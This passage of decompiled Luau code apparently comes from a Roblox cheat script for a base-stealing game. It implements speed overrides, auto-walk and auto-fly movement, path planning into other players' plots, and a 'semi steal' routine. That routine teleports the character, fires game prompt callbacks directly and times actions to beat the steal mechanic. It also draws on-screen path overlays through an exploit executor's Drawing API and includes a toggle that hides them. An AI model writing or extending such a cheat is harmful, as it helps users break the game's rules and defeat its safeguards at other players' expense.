          3.67094941e-08,
          1,
          -2.35254749e-08,
          -0.0130875716,
          2.40038975e-08,
          0.999914348
        )
        return Vector3.new(
          transform2.LookVector.X + transform2.RightVector.X * 0.1,
          0,
          transform2.LookVector.Z + transform2.RightVector.Z * 0.1
        ).Unit
      end
      local v_637 = fn_152()
      v_635 = nil
      flag_35 = false
      fn_150 = function(p_419)
        task.spawn(profiler:Wrap("Auto walk operation", function()
          local v_638 = p_419 and v_636 or v_637
          local unit3 = Vector3.new(v_638.X, 0, v_638.Z).Unit
          if v_635 then
            v_635:Disconnect()
          end
          flag_35 = true
          local function fn_153()
            local v_639 = fn_110 and fn_110()
            if v_639 then
              v_639:Disable()
            end
          end
          fn_153()
          local heartbeat2 = runService3.Heartbeat
          local connect2 = heartbeat2.Connect
          local carpetMovement = profiler:Wrap("Carpet movement", function()
            local character13 = localPlayer2.Character
            character13 = character13 and character13:FindFirstChild("HumanoidRootPart")
            if not character13 then
              if v_635 then
                v_635:Disconnect()
                v_635 = nil
              end
              fn_138("carpet")
              return
            end
            local v_640
            if actions.isGiantPotionActive() then
              v_640 = settings.giantSpeedValue
            elseif localPlayer2:GetAttribute("Stealing") ~= nil then
              v_640 = actions.getStealingSpeed()
            else
              v_640 = settings.speedValue
            end
            local position18 =
              Vector3.new(unit3.X * v_640, character13.AssemblyLinearVelocity.Y, unit3.Z * v_640)
            if not fn_140("carpet", character13, position18) then
              actions._cf248(character13, position18)
            end
          end, "elapsed")
          v_635 = connect2(heartbeat2, carpetMovement)
          local v_641 = tick()
          while true do
            if running2 and tick() - v_641 < 6 then
              if localPlayer2:GetAttribute("Stealing") ~= nil then
                task.wait(0.1)
                continue
              end
            end
            break
          end
          if v_635 then
            v_635:Disconnect()
            v_635 = nil
          end
          fn_138("carpet")
          local function fn_154()
            local v_642 = localPlayer2.Character
              and localPlayer2.Character:FindFirstChildOfClass("Humanoid")
            if v_642 then
              v_642:Move(Vector3.zero, false)
            end
          end
          fn_154()
          local function fn_155()
            local v_643 = fn_110 and fn_110()
            if v_643 then
              v_643:Enable()
            end
          end
          fn_155()
          flag_35 = false
        end, "elapsed"))
      end
    end
    do
      local new6 = Vector3.new
      local getFindFirstChild = function(p_420)
        return p_420 and p_420:FindFirstChild("MainRoot")
      end
      local function fn_156(p_421)
        local v_644 = getFindFirstChild(p_421)
        return v_644 and v_644.CFrame or nil
      end
      actions._cf256 = getFindFirstChild
      actions._cf257 = function(p_422, p_423)
        local v_645 = fn_156(p_422)
        if not (v_645 and p_423) then
          return nil
        end
        return v_645:PointToWorldSpace(p_423)
      end
      actions._cf258 = function(p_424, p_425)
        local v_646 = fn_156(p_424)
        if not (v_646 and p_425) then
          return nil
        end
        return v_646:PointToObjectSpace(p_425)
      end
      actions._cf259 = function(p_426)
        if p_426 >= 30 then
          return 3
        end
        if p_426 >= 12 then
          return 2
        end
        return 1
      end
      actions._cf260 = function(p_427)
        if not (plots and p_427) then
          return nil
        end
        local v_647 = nil
        local v_648 = nil
        for _, el_87 in ipairs(plots:GetChildren()) do
          local v_649 = getFindFirstChild(el_87)
          if v_649 then
            local magnitude8 = (v_649.Position - p_427).Magnitude
            if not v_647 or magnitude8 < v_647 then
              v_647 = magnitude8
              v_648 = el_87
            end
          end
        end
        return v_648, v_647
      end
      actions._cf261 = function(p_428, p_429)
        local v_650 = actions._cf258(p_428, p_429)
        if not v_650 then
          return false
        end
        return math.abs(v_650.X) <= 34
          and v_650.Z >= -34
          and v_650.Z <= 24
          and v_650.Y >= -6
          and v_650.Y <= 64
      end
      actions._cf262 = {
        deliver = { L = new6(18, 6, -26), R = new6(-18, 6, -26) },
        floorTop = { 1.4, 20.4, 37.4 },
        opening = {
          { x = { -22.8, 23.04 }, y = { -0.51, 17.63 }, z = { -25.19, -21.36 } },
          [2] = { x = { -26.51, -22.68 }, y = { 19.19, 34.63 }, z = { 10.57, 24.33 } },
          [3] = { x = { -5.39, 5.88 }, y = { 33.71, 37.5 }, z = { 10, 20.87 } },
        },
        clearance = 4,
        sideClear = -34,
        laneZ = { -34, -38, -42, -46, -52 },
        stand = 3,
      }
      local v_651 = nil
      local v_652 = nil
      local function fn_158()
        if not v_651 then
          v_651 = RaycastParams.new()
          v_651.FilterType = Enum.RaycastFilterType.Exclude
          v_651.IgnoreWater = true
          local function fn_157()
            v_651.RespectCanCollide = true
          end
          fn_157()
        end
        local character14 = localPlayer2.Character
        if character14 ~= v_652 then
          v_652 = character14
          v_651.FilterDescendantsInstances = character14 and { character14 } or {}
        end
        return v_651
      end
      actions._cf263 = function(p_430, p_431)
        local v_653 = actions._cf258(p_430, p_431)
        if not v_653 then
          return 1
        end
        local v_654 = world2:Raycast(p_431, new6(0, -260, 0), fn_158())
        if not v_654 then
          return actions._cf259(v_653.Y)
        end
        local v_655 = actions._cf258(p_430, v_654.Position)
        v_655 = v_655 and v_655.Y or v_653.Y
        local floorTop2 = actions._cf262.floorTop
        local num_46 = 1
        local huge8 = math.huge
        for idx_30 = 1, #floorTop2 do
          if floorTop2[idx_30] - 2.5 <= v_655 then
            local v_656 = math.abs(v_655 - floorTop2[idx_30])
            if v_656 < huge8 then
              huge8 = v_656
              num_46 = idx_30
            end
          end
        end
        return num_46
      end
      local function fn_159(p_432)
        return (p_432[1] + p_432[2]) * 0.5
      end
      local function fn_160(p_433, p_434)
        local v_657 = p_433[1] + 4
        local v_658 = p_433[2] - 4
        if v_657 > v_658 then
          return fn_159(p_433)
        end
        if not p_434 then
          return fn_159(p_433)
        end
        return math.clamp(p_434, v_657, v_658)
      end
      actions._cf264 = function(p_435, p_436)
        local v_659 = actions._cf262
        local tbl_75 = {}
        local num_47 = math.clamp(tonumber(p_435) or 1, 1, 3)
        local v_660 = p_436 and p_436.X or nil
        local v_661 = p_436 and p_436.Z or nil
        if num_47 == 3 then
          local v_662 = v_659.opening[3]
          local v_663 = fn_160(v_662.x, v_660)
          local v_664 = fn_160(v_662.z, v_661)
          tbl_75[#tbl_75 + 1] = new6(v_663, v_659.floorTop[3] + v_659.stand, v_664)
          tbl_75[#tbl_75 + 1] = new6(v_663, v_659.floorTop[2] + v_659.stand, v_664)
          num_47 = 2
        end
        if num_47 == 2 then
          local v_665 = v_659.opening[2]
          local v_666 = v_659.floorTop[2] + v_659.stand
          local v_667 = fn_160(v_665.z, v_661)
          tbl_75[#tbl_75 + 1] = new6(fn_159(v_665.x), v_666, v_667)
          tbl_75[#tbl_75 + 1] = new6(v_659.sideClear, v_666, v_667)
          return tbl_75
        end
        local v_668 = v_659.opening[1]
        local v_669 = v_659.floorTop[1] + v_659.stand
        local v_670 = fn_160(v_668.x, v_660)
        tbl_75[#tbl_75 + 1] = new6(v_670, v_669, fn_159(v_668.z))
        tbl_75[#tbl_75 + 1] = new6(v_670, v_669, v_668.z[1] - v_659.clearance)
        return tbl_75
      end
      actions.pathPlanning = function(p_437, p_438)
        if not (p_437 and p_438 and getFindFirstChild(p_438)) then
          return nil
        end
        local v_671 = actions._cf262
        local tbl_76 = {}
        local function fn_161(p_439)
          if p_439 and (#tbl_76 == 0 or (p_439 - tbl_76[#tbl_76]).Magnitude > 0.75) then
            tbl_76[#tbl_76 + 1] = p_439
          end
        end
        local v_672 = actions._cf260(p_437)
        if v_672 and v_672 ~= p_438 and actions._cf261(v_672, p_437) then
          local v_673 = getFindFirstChild(p_438)
          local v_674 = actions._cf264(
            actions._cf263(v_672, p_437),
            v_673 and actions._cf258(v_672, v_673.Position) or nil
          )
          if v_674 then
            local huge9 = math.huge
            local num_48 = 1
            for idx_31 = 1, #v_674 do
              local magnitude9 = (actions._cf257(v_672, v_674[idx_31]) - p_437).Magnitude
              if magnitude9 < huge9 then
                huge9 = magnitude9
                num_48 = idx_31
              end
            end
            for idx_32 = num_48, #v_674 do
              fn_161(actions._cf257(v_672, v_674[idx_32]))
            end
          end
        end
        p_437 = #tbl_76 > 0 and tbl_76[#tbl_76] or p_437
        local function fn_162(p_440, p_441)
          do
            return
          end
          return world2:Raycast(p_440, p_441 - p_440, fn_158()) ~= nil
        end
        local tbl_77 = {}
        for _, el_88 in ipairs({ "L", "R" }) do
          local v_675 = v_671.deliver[el_88]
            and actions._cf257(p_438, v_671.deliver[el_88])
          if v_675 then
            tbl_77[#tbl_77 + 1] = { k = el_88, w = v_675, d = (v_675 - p_437).Magnitude }
          end
        end
        table.sort(tbl_77, function(p_442, p_443)
          return p_442.d < p_443.d
        end)
        local w3 = tbl_77[1] and tbl_77[1].w
        local flag_36 = false
        for _, el_89 in ipairs(tbl_77) do
          if not fn_162(p_437, el_89.w) then
            w3 = el_89.w
            flag_36 = true
            break
          end
        end
        local tbl_78 = nil
        if not flag_36 then
          tbl_78 = nil
          for _, el_90 in ipairs(v_671.laneZ) do
            for _, el_91 in ipairs(tbl_77) do
              local v_676 = v_671.deliver[el_91.k]
              local v_677 = actions._cf257(p_438, new6(v_676.X, v_676.Y, el_90))
              if v_677 and not fn_162(p_437, v_677) and not fn_162(v_677, el_91.w) then
                tbl_78 = { v_677 }
                w3 = el_91.w
                break
              end
            end
            if not tbl_78 then
              continue
            end
            break
          end
        end
        if not tbl_78 and not flag_36 and v_672 then
          local v_678 = actions._cf258(v_672, p_437)
          for _, el_92 in ipairs(v_671.laneZ) do
            local v_679 =
              actions._cf257(v_672, new6(v_678.X, v_671.deliver.L.Y, el_92))
            if v_679 and not fn_162(p_437, v_679) then
              for _, el_93 in ipairs(tbl_77) do
                local v_680 = v_671.deliver[el_93.k]
                local v_681 =
                  actions._cf257(p_438, new6(v_680.X, v_680.Y, el_92))
                if v_681 and not fn_162(v_679, v_681) and not fn_162(v_681, el_93.w) then
                  tbl_78 = { v_679, v_681 }
                  w3 = el_93.w
                  break
                end
              end
            end
            if not tbl_78 then
              continue
            end
            break
          end
        end
        if tbl_78 then
          for _, el_94 in ipairs(tbl_78) do
            fn_161(el_94)
          end
        end
        fn_161(w3)
        local deliveryHitbox = p_438:FindFirstChild("DeliveryHitbox")
        if deliveryHitbox and deliveryHitbox:IsA("BasePart") and w3 then
          local v_682 = deliveryHitbox.CFrame:PointToObjectSpace(w3)
          local v_683 = deliveryHitbox.Size / 2
          local x3 = v_683.X
          local v_684 = math.abs(v_682.X) > x3
          if not v_684 then
            local y3 = v_683.Y
            v_684 = math.abs(v_682.Y) > y3
          end
          local v_685
          if v_684 then
            v_685 = v_684
          else
            local z2 = v_683.Z
            v_685 = math.abs(v_682.Z) > z2
          end
          if v_685 then
            fn_161(deliveryHitbox.Position)
          end
        end
        return #tbl_76 >= 2 and tbl_76 or nil
      end
    end
    actions.pathPlanning = profiler:Wrap("Path planning", actions.pathPlanning, "elapsed")
    do
      local flag_37 = false
      local function fn_163()
        local v_686
        if actions.isGiantPotionActive() then
          v_686 = settings.giantSpeedValue or 40
        elseif localPlayer2:GetAttribute("Stealing") ~= nil then
          v_686 = actions.getStealingSpeed() or 31
        else
          v_686 = settings.speedValue or 30
        end
        local v_687 = localPlayer2.Character and localPlayer2.Character:FindFirstChildWhichIsA("Humanoid")
        v_687 = v_687 and v_687.WalkSpeed or 0
        if not (v_686 < v_687) then
          v_687 = v_686
        end
        return v_687
      end
      local v_688 = nil
      local v_689 = nil
      local function fn_167()
        if v_689 then
          local function fn_164()
            v_689:Disconnect()
          end
          fn_164()
          v_689 = nil
        end
        if v_688 then
          for idx_33 = 1, #v_688 do
            local v_690 = v_688[idx_33]
            local function fn_165()
              v_690.d.Visible = false
            end
            fn_165()
            local function fn_166()
              v_690.d:Remove()
            end
            fn_166()
          end
          v_688 = nil
        end
      end
      local function fn_168(p_444)
        fn_167()
        if not Drawing then
          return
        end
        local v_691 = accent4 and typeof(accent4) == "Color3" and accent4 or Color3.fromRGB(120, 200, 255)
        local tbl_79 = {}
        for idx_34 = 1, #p_444 - 1 do
          local getNew3 = function()
            return Drawing.new("Line")
          end
          local v_692 = getNew3()
          if v_692 then
            v_692.Thickness = 2
            v_692.Color = v_691
            v_692.Transparency = 0.9
            v_692.Visible = false
            tbl_79[#tbl_79 + 1] =
              { kind = "line", d = v_692, a = p_444[idx_34], b = p_444[idx_34 + 1] }
          end
        end
        for idx_35 = 1, #p_444 do
          local getNew4 = function()
            return Drawing.new("Circle")
          end
          local v_693 = getNew4()
          if v_693 then
            v_693.Thickness = 2
            v_693.NumSides = 16
            v_693.Radius = 4
            v_693.Color = v_691
            v_693.Filled = false
            v_693.Transparency = 1
            v_693.Visible = false
            tbl_79[#tbl_79 + 1] = { kind = "pip", d = v_693, p = p_444[idx_35] }
          end
        end
        if #tbl_79 == 0 then
          return
        end
        v_688 = tbl_79
        local renderStepped = runService3.RenderStepped
        local connect3 = renderStepped.Connect
        local flightPathVisuals = profiler:Wrap("Flight path visuals", function()
          local camera = world2.CurrentCamera
          if not camera then
            return
          end
          for _, visual in ipairs(v_688 or {}) do
            if visual.kind == "line" then
              local first, firstVisible = camera:WorldToViewportPoint(visual.a)
              local second, secondVisible = camera:WorldToViewportPoint(visual.b)
              visual.d.Visible = not settings.quickHide and firstVisible and secondVisible
              if visual.d.Visible then
                visual.d.From = Vector2.new(first.X, first.Y)
                visual.d.To = Vector2.new(second.X, second.Y)
              end
            else
              local point, visible = camera:WorldToViewportPoint(visual.p)
              visual.d.Visible = not settings.quickHide and visible
              if visible then
                visual.d.Position = Vector2.new(point.X, point.Y)
              end
            end
          end
        end, "elapsed")
        v_689 = connect3(renderStepped, flightPathVisuals)
      end
      local autoFlyOperation = profiler:Wrap("Auto fly operation", function(p_445)
        if #p_445 < 1 then
          return
        end
        fn_168(p_445)
        actions._cf242()
        local v_694 = actions.getCharacterRoot()
        if not v_694 then
          fn_167()
          return
        end
        local huge10 = math.huge
        local num_49 = 1
        for idx_36 = 1, #p_445 do
          local magnitude10 = (v_694.Position - p_445[idx_36]).Magnitude
          if magnitude10 < huge10 then
            huge10 = magnitude10
            num_49 = idx_36
          end
        end
        local v_695 = p_445[num_49]
        local flag_38 = false
        local heartbeat3 = runService3.Heartbeat
        local connect4 = heartbeat3.Connect
        local flightMovement = profiler:Wrap("Flight movement", function()
          if flag_38 then
            return
          end
          local v_696 = localPlayer2.Character
            and localPlayer2.Character:FindFirstChild("HumanoidRootPart")
          if not v_696 then
            return
          end
          local v_697 = v_695 - v_696.Position
          local magnitude11 = v_697.Magnitude
          if magnitude11 < 0.001 then
            return
          end
          local v_698 = fn_163()
          local v_699 = v_697 / magnitude11
          local function fn_169()
            if v_697.Y < -2 then
              local position19 = Vector3.new(v_699.X * v_698, v_696.AssemblyLinearVelocity.Y, v_699.Z * v_698)
              if not fn_140("fly", v_696, position19) then
                actions._cf248(v_696, position19)
              end
            else
              local v_700 = v_699 * v_698
              if not fn_140("fly", v_696, v_700, true) then
                actions._cf248(v_696, v_700, true)
              end
            end
          end
          fn_169()
        end, "elapsed")
        local v_701 = connect4(heartbeat3, flightMovement)
        flag_35 = true
        while true do
          if running2 and num_49 <= #p_445 then
            if settings.autoFlyToBase then
              if localPlayer2:GetAttribute("Stealing") ~= nil then
                local v_702 = actions.getCharacterRoot()
                if v_702 then
                  v_695 = p_445[num_49]
                  local v_703 = tick()
                  local v_704 = num_49 == #p_445 and 3 or 4
                  local position20 = v_702.Position
                  local v_705 = tick()
                  while running2 do
                    if settings.autoFlyToBase then
                      if localPlayer2:GetAttribute("Stealing") ~= nil then
                        local v_706 = actions.getCharacterRoot()
                        if v_706 then
                          if not ((v_695 - v_706.Position).Magnitude < v_704) then
                            local num_50 = 5
                            if not (tick() - v_703 > num_50) then
                              if (v_706.Position - position20).Magnitude > 1.5 then
                                position20 = v_706.Position
                                v_705 = tick()
                              elseif 0.5 < tick() - v_705 then
                                local v_707 = localPlayer2.Character
                                  and localPlayer2.Character:FindFirstChildOfClass("Humanoid")
                                if v_707 then
                                  local function fn_170()
                                    v_707.Jump = true
                                  end
                                  fn_170()
                                  local function fn_171()
                                    v_707:ChangeState(Enum.HumanoidStateType.Freefalling)
                                  end
                                  fn_171()
                                end
                                v_705 = tick()
                              end
                              task.wait()
                              continue
                            end
                          end
                        end
                      end
                    end
                    break
                  end
                  num_49 += 1
                  continue
                end
              end
            end
          end
          break
        end
        flag_38 = true
        flag_35 = false
        if v_701 then
          v_701:Disconnect()
        end
        fn_138("fly")
        local v_708 = actions.getCharacterRoot()
        if v_708 then
          local function fn_172()
            actions._cf248(v_708, Vector3.new(0, v_708.AssemblyLinearVelocity.Y, 0))
            actions.stopRootVelocity(v_708)
          end
          fn_172()
        end
        fn_167()
      end, "elapsed")
      local function fn_173()
        if not running2 or not settings.autoFlyToBase then
          return
        end
        if flag_37 or flag_35 then
          return
        end
        local v_709 = actions.getCharacterRoot()
        if not v_709 then
          return
        end
        local v_710 = actions._cf207()[1]
        if not v_710 then
          return
        end
        flag_37 = true
        local v_711 = actions.pathPlanning(v_709.Position, v_710)
        if not v_711 or #v_711 < 2 then
          flag_37 = false
          return
        end
        if (v_711[1] - v_709.Position).Magnitude > 0.5 then
          table.insert(v_711, 1, v_709.Position)
        end
        autoFlyOperation(v_711)
        flag_37 = false
      end
      actions._cf265 = fn_173
      local num_51 = 0
      local onS140getattributechangedsignalstealingconnect = function()
        if not running2 then
          return
        end
        if not settings.autoFlyToBase then
          return
        end
        if localPlayer2:GetAttribute("Stealing") == nil then
          return
        end
        if flag_37 or flag_35 then
          return
        end
        if tick() - num_51 < 0.35 then
          return
        end
        num_51 = tick()
        task.spawn(function()
          fn_173()
        end)
      end
      trackConnection2(
        localPlayer2
          :GetAttributeChangedSignal("Stealing")
          :Connect(onS140getattributechangedsignalstealingconnect)
      )
      if localPlayer2:GetAttribute("Stealing") ~= nil then
        task.spawn(onS140getattributechangedsignalstealingconnect)
      end
    end
    local num_52 = 125
    local num_53 = 450
    state2.semiStealMap = {
      [1] = {
        podiums = { "1", "10" },
        pairs = {
          { p = Vector3.new(-337, -5, 103), g = Vector3.new(-348, -7, 82) },
          { p = Vector3.new(-337, -5, 22), g = Vector3.new(-349.43, -6.78, 37.47) },
        },
      },
      [2] = {
        podiums = { "2", "9" },
        pairs = {
          { p = Vector3.new(-330, -6, 102), g = Vector3.new(-349, -5, 28) },
          { p = Vector3.new(-329, -5, 18), g = Vector3.new(-347, -7, 32) },
        },
      },
      [3] = {
        podiums = { "3", "8" },
        pairs = {
          { p = Vector3.new(-323, -5, 102), g = Vector3.new(-345, -7, 92) },
          { p = Vector3.new(-323, -4, 18), g = Vector3.new(-344, -7, 29) },
        },
      },
      [4] = {
        podiums = { "4", "7" },
        pairs = {
          { p = Vector3.new(-316, -5, 102), g = Vector3.new(-338.45, -6.4, 93.6) },
          { p = Vector3.new(-315, -5, 18), g = Vector3.new(-337.5, -6.4, 26.28) },
        },
      },
      [5] = {
        podiums = { "5", "6" },
        pairs = {
          { p = Vector3.new(-308, -5, 102), g = Vector3.new(-330.149768, -6.2, 95.804212) },
          { p = Vector3.new(-308, -5, 18), g = Vector3.new(-331.06, -6.1, 24.62) },
        },
      },
      [6] = {
        podiums = { "6", "5" },
        pairs = {
          { p = Vector3.new(-307, -6, 125), g = Vector3.new(-320.6, -5.7, 111.75) },
          { p = Vector3.new(-308, -5, -6), g = Vector3.new(-319.947122, -6.1, 7.094059) },
        },
      },
      [7] = {
        podiums = { "7", "4" },
        pairs = {
          { p = Vector3.new(-315, -5, 125), g = Vector3.new(-326.61, -5.8, 110.02) },
          { p = Vector3.new(-315, -6, -6), g = Vector3.new(-325.369747, -6.4, 8.471019) },
        },
      },
      [8] = {
        podiums = { "8", "3" },
        pairs = {
          { p = Vector3.new(-322, -5, 125), g = Vector3.new(-331.23, -5.9, 108.39) },
          { p = Vector3.new(-323, -4, -6), g = Vector3.new(-330.849652, -7, 10.079223) },
        },
      },
      [9] = {
        podiums = { "9", "2" },
        pairs = {
          { p = Vector3.new(-330, -5, 125), g = Vector3.new(-335.55, -12, 106.8) },
          { p = Vector3.new(-329, -5, -5), g = Vector3.new(-334.380393, -7, 11.126108) },
        },
      },
      [10] = {
        podiums = { "10", "1" },
        pairs = {
          { p = Vector3.new(-337, -6, 125), g = Vector3.new(-338.61, -6.1, 106.09) },
          { p = Vector3.new(-337, -5, -5), g = Vector3.new(-338.430115, -6.78, 11.939739) },
        },
      },
    }
    actions.semiStealMap = state2.semiStealMap
    actions._cf267 = function(p_446)
      local v_712 = actions.semiStealMap[p_446] or actions.semiStealMap[1]
      if not v_712 then
        return nil
      end
      local v_713 = actions.getCharacterRoot()
      local huge11 = math.huge
      local v_714 = nil
      for _, el_95 in ipairs(actions.enemyPlotLookup()) do
        local animalPodiums2 = el_95:FindFirstChild("AnimalPodiums")
        if animalPodiums2 then
          for _, el_96 in ipairs(v_712.podiums) do
            local v_715 = animalPodiums2:FindFirstChild(el_96)
            local v_716 = v_715 and v_715:FindFirstChild("Claim")
            v_716 = v_716 and v_716:FindFirstChild("Main")
            if v_715 and v_716 then
              local v_717 = v_713 and (v_713.Position - v_716.Position).Magnitude or 0
              if v_717 < huge11 then
                huge11 = v_717
                v_714 = v_715
              end
            end
          end
        end
      end
      return v_714
    end
    actions._cf268 = function()
      actions.semiStealDispatch(state2.semiSlot or 1)
    end
    actions.semiStealDispatch = function(p_447)
      if flag_27 then
        return
      end
      local timestamp2 = nil
      flag_27 = true
      local stealBar = tbl_36["Steal Bar"]
      if stealBar then
        stealBar.Visible = false
      end
      num_35 += 1
      local v_719 = num_35
      task.spawn(profiler:Wrap("Semi steal operation", function()
        local function fn_176()
          while (state2.autoStealInFlight or 0) > 0 do
            task.wait(0.01)
          end
          local character15 = localPlayer2.Character
          local v_720 = character15 and character15:FindFirstChild("HumanoidRootPart")
          if not v_720 then
            return
          end
          local v_721 = actions.semiStealMap[p_447] or actions.semiStealMap[1]
          local v_722 = actions._cf236() == rec_18
          local v_723 = actions._cf237(v_721.podiums, v_721.pairs)
          if not v_723 or not v_723.prompt or not v_723.prompt.Parent then
            return
          end
          local v_724 = actions.resolvePromptCallbacks(v_723.prompt)
          if not v_724 then
            return
          end
          local routePair = v_723.routePair or v_721.pairs[1]
          local p2 = routePair.p
          local g2 = routePair.g
          if not timestamp2 then
            for _, el_98 in ipairs(v_724.hold) do
              task.spawn(el_98)
            end
          end
          local v_725 = timestamp2 or tick()
          actions._cf269("Brainrot")
          local position21 = Vector3.new(-353, -5, 7)
          local position22 = Vector3.new(-355, -5, 114)
          local v_726 = v_721.floatUp and Vector3.new(p2.X, -5, p2.Z) or p2
          local tbl_91
          if p2.Z >= 60 then
            tbl_91 = { position21, position22, v_726 }
          else
            tbl_91 = { position22, position21, v_726 }
          end
          local huge13 = math.huge
          local num_56 = 1
          for idx_37 = 1, #tbl_91 do
            local magnitude13 = (v_720.Position - tbl_91[idx_37]).Magnitude
            if magnitude13 < huge13 then
              huge13 = magnitude13
              num_56 = idx_37
            end
          end
          local magnitude14 = (v_720.Position - tbl_91[num_56]).Magnitude
          for idx_38 = num_56, #tbl_91 - 1 do
            magnitude14 += (tbl_91[idx_38] - tbl_91[idx_38 + 1]).Magnitude
          end
          local v_727 = settings.semiHold
          local flag_39 = false
          if not v_721.floatUp then
            local backpack8 = localPlayer2:FindFirstChild("Backpack")
            character15 = character15 and character15:FindFirstChild("Grapple Hook")
              or backpack8 and backpack8:FindFirstChild("Grapple Hook")
            flag_39 = settings.semiMoveMode == "Fast Walk"
              and character15 ~= nil
              and (state2.grappleUseRemote ~= nil or state2.useItemRemote ~= nil)
          end
          local v_728 = magnitude14 / (flag_39 and num_53 or num_52)
          if not v_721.floatUp and not flag_39 then
            local v_729 = v_725 + v_727 - 0.317 - v_728 - tick()
            if 0 < v_729 then
              task.wait(v_729)
            end
          end
          local v_730 = tick()
          local flag_40 = false
          if flag_39 then
            local function fn_174()
              flag_40 = actions.fastMovement() == true
            end
            fn_174()
          end
          fn_144(v_720, tbl_91, flag_40)
          local v_731 = tick() - v_730
          if v_731 > 0.05 then
            if flag_40 then
              num_53 = magnitude14 / v_731
            else
              num_52 = magnitude14 / v_731
            end
          end
          if not v_721.floatUp then
            v_720.CFrame = CFrame.new(p2)
          end
          if v_721.floatUp then
            local base5 = v_723.base
            local function fn_175()
              if not base5 or not base5.Parent then
                return nil
              end
              local w2_1 = function()
                return base5:GetPivot()
              end
              local w2_2 = w2_1()
              return w2_2 and w2_2.Position or nil
            end
            local v_732 = tick()
            for _, el_99 in ipairs(v_724.hold) do
              task.spawn(el_99)
            end
            if settings.semiAlignCam then
              actions._cf270(v_722, 3)
            end
            state2.semiFloating = true
            task.spawn(function()
              while state2.semiFloating do
                local w14 = localPlayer2.Character
                  and localPlayer2.Character:FindFirstChild("HumanoidRootPart")
                if w14 then
                  local w2 = fn_175()
                  if w2 then
                    local w9 = w2.Z - w14.Position.Z
                    actions._cf248(
                      w14,
                      Vector3.new(
                        math.clamp((w2.X - w14.Position.X) * 8, -50, 50),
                        50,
                        math.clamp(w9 * 8, -50, 50)
                      ),
                      true
                    )
                  end
                  task.wait()
                  continue
                end
                break
              end
            end)
            local v_733 = nil
            while tick() - v_732 < 2.6 do
              local v_734 = actions.getCharacterRoot()
              local v_735 = fn_175()
              if v_734 and v_735 and (v_734.Position - v_735).Magnitude <= 12 then
                v_733 = v_733 or tick()
              else
                v_733 = nil
              end
              local v_736
              if v_733 then
                local num_57 = 0.5
                v_736 = tick() - v_733 >= num_57
              else
                v_736 = v_733
              end
              v_736 = v_736 and tick() - v_732 >= 1.3
              if not v_736 then
                task.wait()
                continue
              end
              break
            end
            actions._cf243()
            for _, el_100 in ipairs(v_724.trigger) do
              task.spawn(el_100)
            end
            state2.semiFloating = false
            v_720.CFrame = CFrame.new(g2)
          else
            local v_737 = v_725 + v_727 - 0.015
            if settings.semiAlignCam then
              actions._cf270(v_722, 3)
            end
            task.wait(math.max(0.35, v_737 - tick()))
            actions._cf243()
            actions._cf242()
            v_720.CFrame = CFrame.new(g2)
            task.wait(0.015)
            for _, el_101 in ipairs(v_724.trigger) do
              task.spawn(el_101)
            end
            local v_738 = tick()
            while localPlayer2:GetAttribute("Stealing") == nil do
              if not (1 <= tick() - v_738) then
                task.wait(0.1)
                continue
              end
              break
            end
            state2.semiFloating = false
          end
          if localPlayer2:GetAttribute("Stealing") ~= nil then
            if settings._8764459bce79 then
              fn_150(v_722)
            end
            if settings.autoSpamAfterSteal then
              local v_739 = actions.enemyRanking(1)[1]
              if v_739 then
                actions._cf271(v_739, settings.stealSpamCmds)
              end
            end
          end
        end
        local operationOk, operationError = pcall(fn_176)
        if num_35 == v_719 then
          state2.semiFloating = false
          if state2.semiPlatform then
            local function fn_177()
              state2.semiPlatform:Destroy()
            end
            fn_177()
            state2.semiPlatform = nil
          end
          local function fn_178()
            local character16 = localPlayer2.Character
            character16 = character16 and character16:FindFirstChild("HumanoidRootPart")
            if character16 and character16.Anchored then
              character16.Anchored = false
            end
          end
          fn_178()
          actions._cf272()
          flag_27 = false
        end
        if not operationOk then
          error(operationError, 0)
        end
      end, "elapsed"))
    end
    actions.semiStealDispatch = profiler:Wrap("Semi steal dispatch", actions.semiStealDispatch, "elapsed")
    do
      local proximityPromptService = services.ProximityPromptService
      local function fn_179(p_448, p_449)
        local v_740 = actions.getCharacterRoot()
        local v_741 = fn_118(p_448)
        local v_742 = v_740 ~= nil and v_741 ~= nil
        local v_743
        if v_742 then
          v_743 = (v_740.Position - v_741).Magnitude <= (p_449 or 10)
        else
          v_743 = v_742
        end
        return v_743
      end
      local v_744 = RaycastParams.new()
      v_744.FilterType = Enum.RaycastFilterType.Exclude
      v_744.IgnoreWater = true
      local function fn_180(p_450)
        local v_745 = actions.getCharacterRoot()
        local v_746 = fn_118(p_450)
        if not (v_745 and v_746) then
          return false
        end
        v_744.FilterDescendantsInstances = { localPlayer2.Character }
        local v_747 = workspace:Raycast(v_745.Position, v_746 - v_745.Position, v_744)
        return v_747 == nil or (v_747.Position - v_746).Magnitude <= 4
      end
      actions.canUseStealTech = function(prompt)
        if not prompt or not prompt.Parent then
          return false
        end
        if not fn_179(prompt, 10) then
          return false
        end
        local root = actions.getCharacterRoot()
        if not root then
          return false
        end
        local plot = prompt.Parent
        while plot and plot.Parent ~= plots do
          plot = plot.Parent
        end
        if plot then
          local stealHitbox = plot:FindFirstChild("StealHitbox")
          if stealHitbox and stealHitbox:IsA("BasePart") then
            local lp = stealHitbox.CFrame:PointToObjectSpace(root.Position)
            local hs = stealHitbox.Size * 0.5
            if math.abs(lp.X) > hs.X + 0.5 or math.abs(lp.Z) > hs.Z + 0.5 then
              return false
            end
            return true
          elseif actions._cf261 and not actions._cf261(plot, root.Position) then
            return false
          end
        end
        return fn_180(prompt)
      end
      actions._cf270 = function(p_451)
        local camera4 = workspace.CurrentCamera
        local character17 = localPlayer2.Character
        character17 = character17 and character17:FindFirstChild("HumanoidRootPart")
        if not (camera4 and character17) then
          return
        end
        local rEF = (p_451 and rec_18 or rec_19).REF
        local position23 = Vector3.new(rEF.X - character17.Position.X, 0, rEF.Z - character17.Position.Z)
        if position23.Magnitude < 0.01 then
          return
        end
        local num_58 = 90
        local v_748 =
          math.rad(math.floor(math.deg(math.atan2(position23.X, position23.Z)) / 90 + 0.5) * num_58)
        local cos2 = math.cos
        local position24 = Vector3.new(math.sin(v_748), 0, cos2(v_748))
        local cFrame = camera4.CFrame
        local v_749 = math.asin(math.clamp(cFrame.LookVector.Y, -1, 1))
        local v_750 = math.cos(v_749)
        local v_751 = position24.Z * v_750
        local unit4 = Vector3.new(position24.X * v_750, math.sin(v_749), v_751).Unit
        local v_752 = character17.Position + Vector3.new(0, 1.5, 0)
        local magnitude15 = (cFrame.Position - v_752).Magnitude
        if magnitude15 < 1 then
          magnitude15 = 12
        end
        local v_753 = v_752 - unit4 * magnitude15
